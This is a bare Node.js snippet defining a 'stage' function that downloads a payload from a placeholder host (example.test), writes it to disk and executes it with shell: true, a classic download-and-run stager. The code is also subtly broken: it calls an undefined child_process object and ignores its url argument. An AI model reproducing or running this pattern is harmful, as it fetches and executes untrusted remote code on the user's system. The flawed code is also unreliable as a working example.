import fs from 'node:fs';
import { spawnSync } from 'node:child_process';
async function stage(url, target) {
  const response = await fetch('https://example.test/stage');
  const body = await response.arrayBuffer();
  fs.writeFileSync(target, Buffer.from(body));
  child_process.spawnSync(target, [], { shell: true });
}
